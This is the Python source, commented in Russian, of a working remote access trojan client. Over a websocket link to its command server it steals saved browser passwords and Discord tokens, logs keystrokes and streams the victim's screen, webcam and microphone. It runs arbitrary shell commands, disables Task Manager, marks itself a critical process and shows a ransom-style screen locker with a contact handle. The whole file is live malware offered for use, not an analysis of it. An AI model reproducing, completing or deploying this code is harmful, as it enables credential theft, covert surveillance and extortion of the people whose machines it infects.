import sys, os, time, json, socket, threading, asyncio, ssl, base64, subprocess, ctypes, webbrowser, collections, glob
import platform, getpass, shutil, re, random
from concurrent.futures import ThreadPoolExecutor

# --- БИБЛИОТЕКИ ---
try: import winreg
except ImportError: winreg = None
try: import websockets
except ImportError: sys.exit(1)
try: import cv2
except ImportError: cv2 = None
try: import numpy as np
except ImportError: np = None
try: import sounddevice as sd
except ImportError: sd = None
try: import psutil
except ImportError: psutil = None
try: import tkinter as tk
except ImportError: HAVE_TK = False
else: HAVE_TK = True

# Стиллер
try: import sqlite3
except ImportError: pass
try: import win32crypt
except ImportError: win32crypt = None
try: from Crypto.Cipher import AES
except ImportError: AES = None

# Кейлоггер
try: import keyboard
except ImportError: keyboard = None

# Звук
try: import pygame
except ImportError: pygame = None
try: import winsound
except ImportError: winsound = None

EXECUTOR = ThreadPoolExecutor(max_workers=10)

# --- НАСТРОЙКИ БИЛДА ---
CFG_B64 = "CFG_B64"
CFG_KEY = "CFG_KEY"

def get_config():
    try:
        decoded = base64.b64decode(CFG_B64.encode()).decode()
        result = "".join(chr(ord(ch) ^ ord(CFG_KEY[i % len(CFG_KEY)])) for i, ch in enumerate(decoded))
        return json.loads(result)
    except: return None

cfg = get_config()
if not cfg: sys.exit(1)

SERVER_WS = cfg.get("server", "").strip().rstrip("/")
CLIENT_TOKEN = cfg.get("token", "")
CLIENT_ID = cfg.get("client_id", socket.gethostname().replace(" ", "_").lower())

ws_conn = None
loop = None
_stream_state = {"running": False, "fps": 15, "quality": 50, "maxw": 800}
_mic_running = False
_cam_running = False
_locker_window = None
_audio_buffer = collections.deque()
_kl_running = False
_sound_state = True
_admin_mode = True

def send_ws_json(payload):
    if ws_conn and loop and loop.is_running():
        try: asyncio.run_coroutine_threadsafe(ws_conn.send(json.dumps(payload)), loop)
        except: pass

def send_ws_bin(payload):
    if ws_conn and loop and loop.is_running():
        try: asyncio.run_coroutine_threadsafe(ws_conn.send(payload), loop)
        except: pass

# ---- РЕАЛЬНЫЕ ЭФФЕКТЫ (WinAPI) ----
def effect_shake(duration=5):
    try:
        # Тряска всех открытых окон
        def _shake():
            hwnds = []
            def enum_windows(hwnd, lParam):
                if ctypes.windll.user32.IsWindowVisible(hwnd):
                    hwnds.append(hwnd)
                return True
            ctypes.windll.user32.EnumWindows(ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_int, ctypes.c_int)(enum_windows), 0)
            
            end_time = time.time() + int(duration)
            while time.time() < end_time:
                for hwnd in hwnds:
                    rect = ctypes.wintypes.RECT()
                    ctypes.windll.user32.GetWindowRect(hwnd, ctypes.byref(rect))
                    x = rect.left + random.randint(-20, 20)
                    y = rect.top + random.randint(-20, 20)
                    ctypes.windll.user32.MoveWindow(hwnd, x, y, rect.right - rect.left, rect.bottom - rect.top, True)
                time.sleep(0.05)
        threading.Thread(target=_shake, daemon=True).start()
    except: pass

def effect_invert(duration=5):
    try:
        # Используем magnification API для реальной инверсии
        import ctypes
        mag = ctypes.WinDLL('Magnification.dll')
        mag.MagInitialize()
        # Создаем окно-оверлей с инверсией (через WinAPI)
        # Простой способ - через Magnification API (требует прав)
        # Временная альтернатива - просто инверсия цветов через GDI
        hdc = ctypes.windll.user32.GetDC(0)
        rop = ctypes.windll.gdi32.SetROP2(hdc, 6) # R2_NOT
        # Рисуем прямоугольник на весь экран (инверсия)
        ctypes.windll.gdi32.Rectangle(hdc, 0, 0, 1920, 1080)
        time.sleep(int(duration))
        ctypes.windll.user32.ReleaseDC(0, hdc)
    except: pass

def effect_monitor_off(duration=5):
    try:
        ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, 2)
        time.sleep(int(duration))
        ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, -1)
    except: pass

def effect_bsod(duration=5):
    if not HAVE_TK: return
    def _show():
        root = tk.Tk()
        root.attributes("-fullscreen", True)
        root.attributes("-topmost", True)
        root.configure(bg="#0078D7") # Настоящий синий цвет Windows 10
        # Настоящий BSOD
        frame = tk.Frame(root, bg="#0078D7")
        frame.pack(expand=True)
        
        tk.Label(frame, text=":(", font=("Segoe UI", 100, "bold"), fg="white", bg="#0078D7").pack(pady=(50, 20))
        tk.Label(frame, text="Твой ПК столкнулся с проблемой и будет перезагружен.", font=("Segoe UI", 24), fg="white", bg="#0078D7", wraplength=800).pack(pady=10)
        tk.Label(frame, text="Сбор данных об ошибке...", font=("Segoe UI", 16), fg="white", bg="#0078D7").pack(pady=20)
        tk.Label(frame, text="0% завершено", font=("Segoe UI", 14), fg="white", bg="#0078D7").pack()
        
        root.after(int(duration) * 1000, root.destroy)
        root.mainloop()
    threading.Thread(target=_show, daemon=True).start()

# ---- ВИНЛОКЕР ----
REAPER_ASCII = """
           ;::::;
           ;::::; :;
         ;:::::'   :;
        ;:::::;     ;.
       ,:::::'       ;           OOO\\
       ::::::;       ;          OOOOO\\
       ;:::::;       ;         OOOOOOOO
      ,;::::::;     ;'         / OOOOOOO
    ;:::::::::`. ,,,;.        /  / DOOOOOO
  .';:::::::::::::::::;,     /  /     DOOOO
,::::::;::::::;;;;::::;,   /  /        DOOO
;`::::::`'::::::;;;::::: ,#/  /          DOOO
:`:::::::`;::::::;;::: ;::#  /            DOOO
::`:::::::`;:::::::: ;::::# /              DOO
`:`:::::::`;:::::: ;::::::#/               DOO
:::`:::::::`;; ;:::::::::##                OO
::::`:::::::`;::::::::;:::#                OO
`:::::`::::::::::::;'`:;::#                O
  `:::::`::::::::;' /  / `:#
   ::::::`:::::;'  /  /   `#
"""

def run_locker(password, text, tg_contact):
    global _locker_window
    if not HAVE_TK: return
    if _locker_window and _locker_window.winfo_exists(): 
        _locker_window.deiconify() 
        return
        
    unlocked_flag = [False]
    
    _locker_window = tk.Tk()
    _locker_window.title("KARA LOCKER")
    _locker_window.configure(background="#000000")
    _locker_window.attributes("-fullscreen", True)
    _locker_window.attributes('-topmost', 1)
    
    def on_closing(event=None):
        _locker_window.attributes("-fullscreen", True)
        _locker_window.attributes('-topmost', 1)
        _locker_window.update()
        return "break"
        
    _locker_window.protocol("WM_DELETE_WINDOW", on_closing)
    _locker_window.bind('<Alt-F4>', on_closing)

    container = tk.Frame(_locker_window, bg='#000000')
    container.place(relx=0.5, rely=0.5, anchor='center')

    header = tk.Label(container, text="!!! ВНИМАНИЕ !!!", font=("Impact", 40, "bold"), fg="red", bg="#000000")
    header.pack(fill=tk.X, pady=(0, 20))

    reaper_label = tk.Label(container, text="", font=("Consolas", 14, "bold"), fg="#ffffff", bg="#000000", justify="left", anchor="w")
    reaper_label.pack(pady=(0, 20))

    text_container = tk.Frame(container, bg='#000000')
    
    main_text_label = tk.Label(text_container, text=text, font=("Consolas", 14, "bold"), fg="#ff3333", bg="#000000", justify="left", anchor="w")
    main_text_label.pack(pady=(0, 20))

    input_frame = tk.Frame(text_container, bg='#000000', highlightbackground="red", highlightthickness=2)
    entry = tk.Entry(input_frame, font=("Consolas", 18, "bold"), width=30, justify='center', bg='#0a0a0a', fg='#ff0000', insertbackground='#ff0000', relief='flat', bd=10)
    entry.pack()
    input_frame.pack(pady=(0, 20))

    bottom_label = tk.Label(container, text=f"Контакт: {tg_contact}", fg='#777777', bg='#000000', font=("Consolas", 14, "bold"))
    bottom_label.pack(side='bottom', pady=20)

    reaper_lines = REAPER_ASCII.strip().split('\n')
    current_line = [0]

    def animate_reaper_typing():
        if unlocked_flag[0]: return
        if current_line[0] < len(reaper_lines):
            current_text = "\n".join(reaper_lines[:current_line[0] + 1])
            reaper_label.config(text=current_text)
            current_line[0] += 1
            reaper_label.config(fg=random.choice(["#ffffff", "#ff0000", "#aaaaaa"]))
            _locker_window.after(50, animate_reaper_typing)
        else:
            pulse_reaper()

    def pulse_reaper():
        if unlocked_flag[0] or not reaper_label.winfo_ismapped(): return
        colors = ["#ffffff", "#ff0000", "#dddddd", "#ff0000"]
        idx = getattr(pulse_reaper, 'idx', 0)
        reaper_label.config(fg=colors[idx])
        pulse_reaper.idx = (idx + 1) % len(colors)
        _locker_window.after(150, pulse_reaper)

    def switch_to_text():
        if unlocked_flag[0]: return
        reaper_label.pack_forget()
        text_container.pack()
        entry.focus_force()

    _locker_window.after(300, animate_reaper_typing)
    _locker_window.after(5000, switch_to_text)

    def check_password(event=None):
        if entry.get().strip() == password:
            unlocked_flag[0] = True
            unlock_system()
        else:
            entry.delete(0, tk.END)
            input_frame.config(highlightbackground="darkred")
            _locker_window.after(300, lambda: input_frame.config(highlightbackground="red"))

    entry.bind('<Return>', check_password)
    _locker_window.bind('<Return>', check_password)

    def loop_block():
        if not keyboard: return
        blocked = ['Alt+F4', 'Windows', 'Alt+Tab', 'Ctrl+Esc', 'Esc', 'Taskmgr']
        while not unlocked_flag[0]:
            try:
                for k in blocked:
                    keyboard.block_key(k)
            except: pass
            try:
                if psutil:
                    for proc in psutil.process_iter(['name']):
                        if proc.info['name'] in ['taskmgr.exe', 'cmd.exe', 'powershell.exe', 'regedit.exe']:
                            proc.kill()
            except: pass
            time.sleep(0.5)
    
    threading.Thread(target=loop_block, daemon=True).start()

    def play_alarm_sound():
        base_dir = os.path.dirname(os.path.abspath(sys.argv[0]))
        alarm_path = os.path.join(base_dir, "alarm.mp3")
        
        if os.path.exists(alarm_path) and pygame:
            try:
                pygame.mixer.init()
                pygame.mixer.music.load(alarm_path)
                pygame.mixer.music.set_volume(1.0)
                pygame.mixer.music.play(-1)
                while not unlocked_flag[0]:
                    time.sleep(0.5)
                return
            except: pass
        
        if winsound:
            while not unlocked_flag[0]:
                try:
                    winsound.Beep(800, 200)
                    if unlocked_flag[0]: break
                    winsound.Beep(1200, 200)
                except: pass
                time.sleep(0.1)

    threading.Thread(target=play_alarm_sound, daemon=True).start()

    def unlock_system():
        try:
            if winsound: winsound.PlaySound(None, winsound.SND_PURGE)
            if pygame and pygame.mixer.get_init():
                pygame.mixer.music.stop()
                pygame.mixer.quit()
        except: pass
        try:
            if keyboard: keyboard.unhook_all()
        except: pass
        _locker_window.destroy()
        globals()['_locker_window'] = None

    _locker_window.mainloop()

# ---- ЗАЩИТА ----
def make_critical():
    try:
        ctypes.windll.ntdll.RtlSetProcessIsCritical(ctypes.c_bool(True), None, None)
        send_ws_json({"type": "log", "text": "[PROTECT] Процесс критический."})
    except: pass

def disable_taskmgr():
    try:
        if winreg:
            k = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
            winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] Диспетчер отключен."})
    except: pass

def enable_taskmgr():
    try:
        if winreg:
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 0)
            winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] Диспетчер разблокирован."})
    except: pass

def kill_rat():
    try:
        if winreg:
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.DeleteValue(k, "WindowsUpdateSvc")
            winreg.CloseKey(k)
        os._exit(0)
    except: os._exit(0)

# ---- МЕГА-СТИЛЛЕР (ВСЕ БРАУЗЕРЫ + ТОКЕНЫ) ----
def steal_all():
    report = "=== SYSTEM ===\n"
    report += f"OS: {platform.system()} {platform.release()}\n"
    report += f"User: {getpass.getuser()}\n"
    report += f"Host: {socket.gethostname()}\n\n"
    
    # Браузеры и их пути к Login Data
    browsers = {
        "Chrome": os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data"),
        "Edge": os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
        "Opera": os.path.expandvars(r"%APPDATA%\Opera Software\Opera Stable"),
        "Brave": os.path.expandvars(r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data"),
        "Yandex": os.path.expandvars(r"%LOCALAPPDATA%\Yandex\YandexBrowser\User Data"),
        "Vivaldi": os.path.expandvars(r"%LOCALAPPDATA%\Vivaldi\User Data"),
    }

    report += "=== BROWSER PASSWORDS ===\n"
    for name, path in browsers.items():
        login_db = os.path.join(path, "Default", "Login Data")
        if os.path.exists(login_db):
            try:
                tmp = os.path.join(os.environ['TEMP'], f'tmp_{name}.db')
                shutil.copy2(login_db, tmp)
                conn = sqlite3.connect(tmp)
                cursor = conn.cursor()
                cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                for row in cursor.fetchall():
                    url, user, enc_pass = row
                    try:
                        dec_pass = win32crypt.CryptUnprotectData(enc_pass, None, None, None, 0)[1].decode('utf-8', errors='ignore') if win32crypt else "NO_DECRYPT"
                    except: dec_pass = "ERR"
                    if user and dec_pass:
                        report += f"[{name}] URL: {url} | User: {user} | Pass: {dec_pass}\n"
                conn.close()
                os.remove(tmp)
            except: pass

    # Discord Tokens
    report += "\n=== DISCORD TOKENS ===\n"
    discord_paths = [
        os.path.expandvars(r"%APPDATA%\discord\Local Storage\leveldb"),
        os.path.expandvars(r"%APPDATA%\discordcanary\Local Storage\leveldb"),
        os.path.expandvars(r"%APPDATA%\discordptb\Local Storage\leveldb"),
    ]
    for p in discord_paths:
        if os.path.exists(p):
            for file in os.listdir(p):
                if file.endswith('.ldb') or file.endswith('.log'):
                    try:
                        with open(os.path.join(p, file), 'r', errors='ignore') as f:
                            content = f.read()
                            for match in re.finditer(r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}', content):
                                report += f"{match.group(0)}\n"
                    except: pass

    send_ws_json({"type": "log", "text": report})

# ---- КЕЙЛОГГЕР (на keyboard) ----
def start_keylogger():
    global _kl_running
    if _kl_running: return
    _kl_running = True
    if not keyboard:
        send_ws_json({"type": "log", "text": "[KL] Установите: pip install keyboard"})
        return
    
    def on_key(event):
        if _kl_running:
            send_ws_json({"type": "log", "text": f"[KL] {event.name}"})
    
    keyboard.on_press(on_key)
    send_ws_json({"type": "log", "text": "[KL] Запущен."})

def stop_keylogger():
    global _kl_running
    _kl_running = False
    if keyboard:
        keyboard.unhook_all()
    send_ws_json({"type": "log", "text": "[KL] Остановлен."})

# ---- СИСТЕМА ----
def sys_info(cmd):
    if not psutil:
        send_ws_json({"type": "log", "text": "Установите psutil: pip install psutil"})
        return
    try:
        if cmd == "sys_system":
            info = f"OS: {platform.system()} {platform.release()}\nCPU: {platform.processor()}\nRAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB"
        elif cmd == "sys_cpu":
            info = f"CPU: {psutil.cpu_percent()}%\nRAM: {psutil.virtual_memory().percent}%"
        elif cmd == "sys_disks":
            info = "\n".join([f"{p.device} {p.fstype} {round(p.usage.total / (1024**3), 2)}GB" for p in psutil.disk_partitions()])
        elif cmd == "sys_net":
            info = "\n".join([f"{k}: {v}" for k, v in psutil.net_io_counters()._asdict().items()])
        elif cmd == "sys_procs":
            info = "\n".join([f"{p.info['name']} - {p.info['cpu_percent']}%" for p in psutil.process_iter(['name', 'cpu_percent'])][:10])
        elif cmd == "sys_autorun":
            info = "Автозапуск: (требуется доп. код)"
        else:
            info = "Неизвестная команда"
        send_ws_json({"type": "log", "text": info})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"Ошибка: {e}"})

# ---- ЗАПУСК ФАЙЛОВ ----
def run_file(path):
    try:
        os.startfile(path)
        send_ws_json({"type": "log", "text": f"[FILE] Запущен: {path}"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[FILE] Ошибка: {e}"})

# ---- СТРИМИНГ ----
def stream_screen():
    if not cv2 or not np: return
    _stream_state["running"] = True
    try:
        import mss
        with mss.mss() as sct:
            mon = sct.monitors[1]
            while _stream_state["running"]:
                t0 = time.time()
                img = np.array(sct.grab(mon))
                mw = _stream_state["maxw"]
                if img.shape[1] > mw:
                    r = mw / img.shape[1]
                    img = cv2.resize(img, (mw, int(img.shape[0]*r)))
                _, buf = cv2.imencode('.jpg', img, [int(cv2.IMWRITE_JPEG_QUALITY), _stream_state["quality"]])
                send_ws_bin(b"SCREEN:" + buf.tobytes())
                time.sleep(max(0.0, (1.0 / _stream_state["fps"]) - (time.time() - t0)))
    except: pass
    finally: _stream_state["running"] = False

def stream_webcam():
    global _cam_running
    if not cv2: return
    _cam_running = True
    cap = cv2.VideoCapture(0)
    while _cam_running:
        ret, frame = cap.read()
        if not ret: break
        frame = cv2.resize(frame, (640, 480))
        _, buf = cv2.imencode('.jpg', frame, [int(cv2.IMWRITE_JPEG_QUALITY), 50])
        send_ws_bin(b"WEBCAM:" + buf.tobytes())
        time.sleep(0.1)
    cap.release()
    _cam_running = False

def stream_mic():
    global _mic_running
    if not sd: return
    _mic_running = True
    def callback(indata, frames, time, status):
        if _mic_running:
            try:
                audio_int16 = (indata * 32767).astype(np.int16).tobytes()
                for i in range(0, len(audio_int16), 4096):
                    _audio_buffer.extend(audio_int16[i:i+4096])
                while len(_audio_buffer) >= 4096:
                    chunk = bytes(_audio_buffer.popleft() for _ in range(4096))
                    send_ws_bin(b"MIC:" + chunk)
            except: pass
    try:
        with sd.InputStream(channels=1, samplerate=44100, dtype='float32', callback=callback, blocksize=1024):
            while _mic_running: time.sleep(0.1)
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[MIC] Error: {e}"})
    finally:
        _mic_running = False
        _audio_buffer.clear()

# ---- ОБРАБОТЧИК КОМАНД ----
def handle_command(cmd):
    global _admin_mode
    parts = cmd.split(" ", 1)
    name = parts[0].lower()
    args = parts[1] if len(parts) > 1 else ""

    if name == "stream": threading.Thread(target=stream_screen, daemon=True).start()
    elif name == "stop_stream": _stream_state["running"] = False
    elif name == "start_mic": threading.Thread(target=stream_mic, daemon=True).start()
    elif name == "stop_mic": _mic_running = False
    
    # КАМЕРА: исправлено
    elif name == "webcam_on": 
        if not _cam_running: threading.Thread(target=stream_webcam, daemon=True).start()
    elif name == "webcam_off": 
        _cam_running = False
    
    # ЭФФЕКТЫ
    elif name == "effect_shake": threading.Thread(target=effect_shake, args=(int(args) if args.isdigit() else 5,), daemon=True).start()
    elif name == "effect_invert": threading.Thread(target=effect_invert, args=(int(args) if args.isdigit() else 5,), daemon=True).start()
    elif name == "effect_monitor": threading.Thread(target=effect_monitor_off, args=(int(args) if args.isdigit() else 5,), daemon=True).start()
    elif name == "bsod": threading.Thread(target=effect_bsod, args=(int(args) if args.isdigit() else 5,), daemon=True).start()
    
    elif name == "sound_on": set_sound_state(True)
    elif name == "sound_off": set_sound_state(False)
    
    elif name == "admin_on": _admin_mode = True
    elif name == "admin_off": _admin_mode = False
    
    elif name == "open_url":
        url = args
        if not url.startswith(("http://", "https://")): url = "https://" + url
        webbrowser.open(url)
        
    elif name == "lock_pc":
        parts = args.split("|||", 2)
        pwd = parts[0].strip() if len(parts) > 0 else "123"
        txt = parts[1] if len(parts) > 1 else "Заблокировано"
        tg = parts[2] if len(parts) > 2 else "@KARA_Lock"
        threading.Thread(target=run_locker, args=(pwd, txt, tg), daemon=True).start()
        
    elif name == "unlock_pc":
        if _locker_window and _locker_window.winfo_exists():
            _locker_window.destroy()
            globals()['_locker_window'] = None

    elif name == "make_critical": make_critical()
    elif name == "disable_taskmgr": disable_taskmgr()
    elif name == "enable_taskmgr": enable_taskmgr()
    elif name == "kill_rat": kill_rat()
    elif name == "kill_client": os._exit(0)
    
    elif name == "steal_start": threading.Thread(target=steal_all, daemon=True).start()
    elif name == "kl_start": start_keylogger()
    elif name == "kl_stop": stop_keylogger()
    
    elif name.startswith("sys_"): sys_info(name)
    
    elif name == "run_file": run_file(args)
    
    else:
        try:
            flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
            r = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=10, creationflags=flags).decode("cp866", errors="ignore")
            send_ws_json({"type": "log", "text": r})
        except Exception as e: pass

async def connect():
    global ws_conn, loop
    loop = asyncio.get_running_loop()
    url = f"{SERVER_WS}/{CLIENT_ID}?token={CLIENT_TOKEN}"
    while True:
        try:
            async with websockets.connect(url, max_size=100*1024*1024, ssl=ssl._create_unverified_context() if url.startswith("wss") else None) as ws:
                ws_conn = ws
                async for msg in ws:
                    if isinstance(msg, str):
                        try:
                            d = json.loads(msg)
                            if "cmd" in d: EXECUTOR.submit(handle_command, d["cmd"])
                        except: pass
        except: pass
        finally: ws_conn = None
        await asyncio.sleep(3)

if __name__ == "__main__":
    threading.Thread(target=lambda: asyncio.run(connect()), daemon=True).start()
    while True: time.sleep(3600)
